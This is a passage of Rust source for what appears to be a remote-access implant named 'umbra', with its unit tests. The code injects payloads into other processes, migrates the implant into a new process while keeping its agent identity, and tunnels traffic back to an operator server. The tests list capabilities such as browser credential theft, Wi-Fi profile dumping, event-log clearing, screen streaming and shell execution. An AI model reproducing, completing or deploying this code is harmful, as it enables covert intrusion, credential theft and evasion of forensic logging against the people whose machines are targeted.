        other => Err(format!(
            "the format {other} of the module is not one I know"
        )),
    };
    match result {
        Ok(outcome) => {
            // The answer of the module is what the operator wants to read,
            // so it is the output of the task.  The report says what the
            // module said about itself.
            let mut answer = Outcome::ok(outcome.material);
            if answer.out.is_empty() {
                // The report is kept for the extra field below, so the
                // bytes that become the output are a copy of it.
                answer.out = outcome.report.clone().into_bytes();
            }
            answer.extra.push(("report", upk::s(&outcome.report)));
            answer.extra.push(("module", upk::s(&name)));
            answer.extra.push(("format", upk::s(&format)));
            answer
        }
        Err(e) => Outcome::err(1, e),
    }
}

/// The format of a module: the one the manifest names, or the one its first
/// bytes tell.
fn module_format(manifest: &crate::manifest::Manifest, data: &[u8]) -> String {
    let declared = manifest.format.trim().to_lowercase();
    if !declared.is_empty() {
        return declared;
    }
    if data.starts_with(b"MZ") {
        return "pe".to_string();
    }
    if data.starts_with(b"\x00asm") {
        return "wasm".to_string();
    }
    "coff".to_string()
}

/// The key a module decrypts with.
///
/// The key is an argument of the module: a script or a webassembly module
/// that decrypts something gets the key from the operator, not from its own
/// body.
fn module_key(manifest: &crate::manifest::Manifest, args: &Value) -> Vec<u8> {
    let raw = crate::manifest::arg_value(manifest, args, "key");
    let raw = raw.trim();
    if raw.is_empty() || raw.len() % 2 != 0 {
        return Vec::new();
    }
    let mut out = Vec::with_capacity(raw.len() / 2);
    let bytes = raw.as_bytes();
    let mut index = 0;
    while index < bytes.len() {
        let high = (bytes[index] as char).to_digit(16);
        let low = (bytes[index + 1] as char).to_digit(16);
        match (high, low) {
            (Some(high), Some(low)) => out.push((high * 16 + low) as u8),
            _ => return Vec::new(),
        }
        index += 2;
    }
    out
}

/// The arguments of a module as the script dialect wants them.
fn module_arguments(
    manifest: &crate::manifest::Manifest,
    args: &Value,
) -> std::collections::BTreeMap<String, String> {
    let mut out = std::collections::BTreeMap::new();
    for arg in &manifest.args {
        let value = crate::manifest::arg_value(manifest, args, &arg.name);
        out.insert(arg.name.clone(), value);
    }
    out
}

/// Inject a payload into a process.
fn inject(ctx: &Context, args: &Value) -> Outcome {
    let mode = args.str_or("mode", "reflect");
    if mode == "migrate" {
        return migrate(ctx, args);
    }
    let pid = args.u64_or("pid", 0) as u32;
    if pid == 0 {
        return Outcome::err(1, "inject requires args.pid");
    }
    // The payload lives in a guard: it leaves no copy in the implant, and
    // it is wiped on every path out of this function.
    let payload = crate::crypto::Zeroizing::new(args.bin_or("data", b""));
    let result = crate::post::inject(pid, &mode, &payload);
    match result {
        Ok(outcome) => Outcome::ok(outcome.report.into_bytes()),
        Err(e) => Outcome::err(1, e),
    }
}

/// Move the work of the implant into another process.
///
/// The task stream survives the move: the new process inherits the identity
/// of the agent, so the server keeps the queue of that agent where it was.
fn migrate(ctx: &Context, args: &Value) -> Outcome {
    let mut plan = crate::migrate::plan_from_args(args);
    if plan.payload.is_empty() && plan.outbound {
        // The implant moves out of its own process: the image that moves is
        // the image it runs from.
        let path = match std::env::current_exe() {
            Ok(path) => path,
            Err(e) => {
                return Outcome::err(
                    1,
                    format!("migrate: the implant does not know its own path: {e}"),
                )
            }
        };
        match std::fs::read(&path) {
            Ok(data) => plan.payload = data,
            Err(e) => {
                return Outcome::err(
                    1,
                    format!("migrate: the implant could not read its own image: {e}"),
                )
            }
        }
    }
    // The environment carries the identity of the agent into the process
    // that takes over.
    plan.env = ctx.handover.clone();
    match crate::migrate::migrate(&plan) {
        Ok(report) => {
            let mut outcome = Outcome::ok(report.text().into_bytes())
                .with("migrated", upk::bool_(true))
                .with("migrate_pid", upk::u(report.pid as u64))
                .with("migrate_spawned", upk::bool_(report.spawned))
                .with("migrate_threads", upk::u(report.threads as u64))
                .with("migrate_agent", upk::s(&ctx.agent_id));
            if report.outbound {
                // The implant leaves: the answer is sent first, and the
                // beacon stops after it.
                outcome = outcome.with("exit_after", upk::bool_(true));
            }
            outcome
        }
        Err(e) => Outcome::err(1, e),
    }
}

/// Whether the outcome asks the beacon to leave its process.
pub fn wants_exit(outcome: &Outcome) -> bool {
    for (key, value) in &outcome.extra {
        if *key == "exit_after" {
            if let Value::Bool(flag) = value {
                return *flag;
            }
        }
    }
    false
}

/// The session the token list is narrowed to.
fn token_session(args: &Value) -> Option<u32> {
    let session = args.u64_or("session", 0);
    if session == 0 {
        None
    } else {
        Some(session as u32)
    }
}

/// The process whose token is duplicated.
fn peer_pid(args: &Value) -> Option<u32> {
    let pid = args.u64_or("pid", 0);
    if pid == 0 {
        None
    } else {
        Some(pid as u32)
    }
}

/// Join the layer-3 tunnel.
fn start_vpn(ctx: &Context, args: &Value) -> Outcome {
    let action = args.str_or("action", "start");
    if action == "relay" {
        // The relay carries the packets of a peer that can only be
        // reached through this agent.  The keys of the session stay
        // between the peer and the server.
        let server = {
            let explicit = args.str_or("addr", "");
            if explicit.is_empty() {
                ctx.vpn_addr.clone()
            } else {
                explicit
            }
        };
        if server.is_empty() {
            return Outcome::err(1, "the relay needs an endpoint (addr or --vpn)");
        }
        let listen = args.str_or("listen", "0.0.0.0:51821");
        let context = ctx.clone();
        // Same as the peer listener above: the thread takes the address it
        // listens on, the report needs the one the operator asked for.
        let listen_for_thread = listen.clone();
        thread::spawn(move || {
            let _ = crate::vpn::relay(&server, &listen_for_thread, context.verbose);
        });
        return Outcome::ok(format!("vpn relay on {listen}\n").into_bytes())
            .with("listen", upk::s(&listen));
    }
    if action != "start" {
        return Outcome::ok(format!("vpn {action}\n").into_bytes());
    }
    let server = {
        let explicit = args.str_or("addr", "");
        if explicit.is_empty() {
            ctx.vpn_addr.clone()
        } else {
            explicit
        }
    };
    if server.is_empty() {
        return Outcome::err(1, "the tunnel needs an endpoint (addr or --vpn)");
    }
    let context = ctx.clone();
    let (tx, rx) = mpsc::channel::<String>();
    thread::spawn(move || {
        let result = crate::vpn::serve(&server, &context.psk, &context.agent_id, context.verbose);
        let _ = tx.send(match result {
            Ok(address) => address,
            Err(e) => format!("error: {e}"),
        });
    });
    match rx.recv_timeout(Duration::from_secs(20)) {
        Ok(address) if !address.starts_with("error:") => {
            // Only the Linux build opens a TUN device and carries
            // traffic.  Elsewhere the join is real (handshake done,
            // address assigned) but nothing flows, and the result says
            // so in words rather than letting "joined" imply a tunnel.
            let text = if cfg!(target_os = "linux") {
                format!("vpn tunnel joined as {address}\n")
            } else {
                format!(
                    "vpn tunnel joined as {address} (no TUN device on this \
                     platform: the session carries no traffic)\n"
                )
            };
            Outcome::ok(text.into_bytes()).with("address", upk::s(&address))
        }
        Ok(address) => Outcome::err(1, address),
        Err(_) => Outcome::err(1, "the tunnel did not answer in time"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_capabilities_match_the_platform() {
        let caps = capabilities();
        // The senses of the desktop and the wipe run on every platform
        // the implant ships, so every host promises them.
        for kind in [
            "window.list",
            "av.survey",
            "screen.stream",
            "wifi.profiles",
            "browser.creds",
            "wipe.survey",
            "host.guide",
        ] {
            assert!(caps.contains(&kind), "{kind} is advertised everywhere");
        }
        // The phone kinds the desktop refuses by name are never promised.
        for kind in ["ui.tap", "sms.dump", "live.screen"] {
            assert!(!caps.contains(&kind), "{kind} is not advertised");
        }
        #[cfg(windows)]
        for kind in ["inject.apc", "process.suspend", "eventlog.clear", "syscall.list"] {
            assert!(caps.contains(&kind), "{kind} is advertised on Windows");
        }
        #[cfg(not(windows))]
        for kind in ["inject.apc", "process.suspend", "eventlog.clear", "syscall.list"] {
            assert!(
                !caps.contains(&kind),
                "{kind} is not advertised off Windows: no arm runs it there"
            );
        }
        #[cfg(unix)]
        assert!(caps.contains(&"icmp.send"), "icmp rides unix sockets");
        #[cfg(not(unix))]
        assert!(!caps.contains(&"icmp.send"), "icmp is not promised on Windows");
        #[cfg(target_os = "linux")]
        assert!(caps.contains(&"vpn"), "the TUN device is Linux");
        #[cfg(not(target_os = "linux"))]
        assert!(!caps.contains(&"vpn"), "no TUN device, no promise");
        #[cfg(not(any(windows, target_os = "macos")))]
        assert!(
            !caps.contains(&"registry"),
            "the registry is a Windows key or a macOS domain"
        );
    }

    #[test]
    fn the_scan_walks_an_ipv6_block() {
        let hosts = expand_target("2001:db8::/126", 16).unwrap();
        assert_eq!(hosts.len(), 4);
        assert_eq!(hosts[0].to_string(), "2001:db8::");
        assert_eq!(hosts[3].to_string(), "2001:db8::3");
    }

    #[test]
    fn the_scan_walks_an_ipv4_block() {
        let hosts = expand_target("10.0.0.0/30", 16).unwrap();
        assert_eq!(hosts.len(), 4);
        assert_eq!(hosts[3].to_string(), "10.0.0.3");
    }

    #[test]
    fn an_ipv6_address_needs_brackets() {
        let ip: std::net::IpAddr = "::1".parse().unwrap();
        assert_eq!(host_port(&ip, 80), "[::1]:80");
        let v4: std::net::IpAddr = "10.0.0.1".parse().unwrap();
        assert_eq!(host_port(&v4, 80), "10.0.0.1:80");
    }

    #[test]
    fn shell_captures_output() {
        let outcome = shell("echo umbra", 10);
        assert_eq!(outcome.code, 0);
        assert!(String::from_utf8_lossy(&outcome.out).contains("umbra"));
    }

    #[cfg(unix)]
    #[test]
    fn shell_does_not_deadlock_on_large_output() {
        // 512 KiB is eight pipe buffers: with "wait, then read" this hangs
        // until the timeout and comes back empty.
        let outcome = shell("head -c 524288 /dev/zero", 10);
        assert_eq!(outcome.code, 0);
        assert!(!outcome.out.is_empty(), "no output captured");
        assert!(outcome.err.is_empty());
    }

    #[test]
    fn drain_keeps_a_bounded_prefix() {
        let kept = drain(std::io::Cursor::new(vec![b'x'; MAX_OUTPUT + 10_000]));
        assert_eq!(kept.len(), MAX_OUTPUT + 4096);
        assert!(kept.iter().all(|b| *b == b'x'));
    }

    fn temp_path(tag: &str) -> std::path::PathBuf {
        // No tempfile dependency: the pid + a counter is unique enough here.
        use std::sync::atomic::{AtomicUsize, Ordering};
        static N: AtomicUsize = AtomicUsize::new(0);
        let n = N.fetch_add(1, Ordering::Relaxed);
        std::env::temp_dir().join(format!("umbra-test-{}-{tag}-{n}", std::process::id()))
    }

    #[test]
    fn download_is_chunked_and_hashed() {
        let path = temp_path("dl");
        std::fs::write(&path, b"0123456789").unwrap();
        let first = download(path.to_str().unwrap(), 0, 4);
        assert_eq!(first.code, 0);
        assert_eq!(&first.out[..], b"0123");
        let eof = |o: &Outcome, key: &str| {
            o.extra
                .iter()
                .find(|(k, _)| *k == key)
                .map(|(_, v)| v.clone())
                .unwrap()
        };
        assert!(matches!(eof(&first, "eof"), Value::Bool(false)));
        assert!(matches!(eof(&first, "total"), Value::Uint(10)));

        let last = download(path.to_str().unwrap(), 8, 4);
        assert_eq!(last.code, 0);
        assert_eq!(&last.out[..], b"89");
        assert!(matches!(eof(&last, "eof"), Value::Bool(true)));
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn download_rejects_bad_ranges() {
        let path = temp_path("dl-bad");
        std::fs::write(&path, b"abc").unwrap();
        let past = download(path.to_str().unwrap(), 99, 4);
        assert_eq!(past.code, 1);
        assert!(past.err.contains("past end"));
        let dir = std::env::temp_dir();
        let is_dir = download(dir.to_str().unwrap(), 0, 4);
        assert_eq!(is_dir.code, 1);
        let missing = download("/nonexistent/umbra/file", 0, 4);
        assert_eq!(missing.code, 1);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn upload_rewrites_from_zero_and_verifies() {
        let path = temp_path("up");
        std::fs::write(&path, b"aaaaaaaaaa").unwrap();
        let short = upload(path.to_str().unwrap(), 0, b"bb", true);
        assert_eq!(short.code, 0);
        assert_eq!(&std::fs::read(&path).unwrap()[..], b"bb");
        // The final chunk reports the whole-file hash, not just the chunk's.
        let digest = short
            .extra
            .iter()
            .find(|(k, _)| *k == "sha256")
            .map(|(_, v)| v.clone())
            .unwrap();
        assert!(
            matches!(digest, Value::Str(ref s) if s == &crate::config::hex_encode(&crate::crypto::sha256(b"bb")))
        );
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn unknown_kind_is_reported() {
        let ctx = Context {
            psk: Vec::new(),
            agent_id: "test".to_string(),
            server: String::new(),
            vpn_addr: String::new(),
            verbose: false,
            handover: Vec::new(),
        };
        let outcome = run(&ctx, "nope", &upk::map(vec![]));
        assert_eq!(outcome.code, 2);
        assert!(outcome.err.contains("unknown task kind"));
    }
}
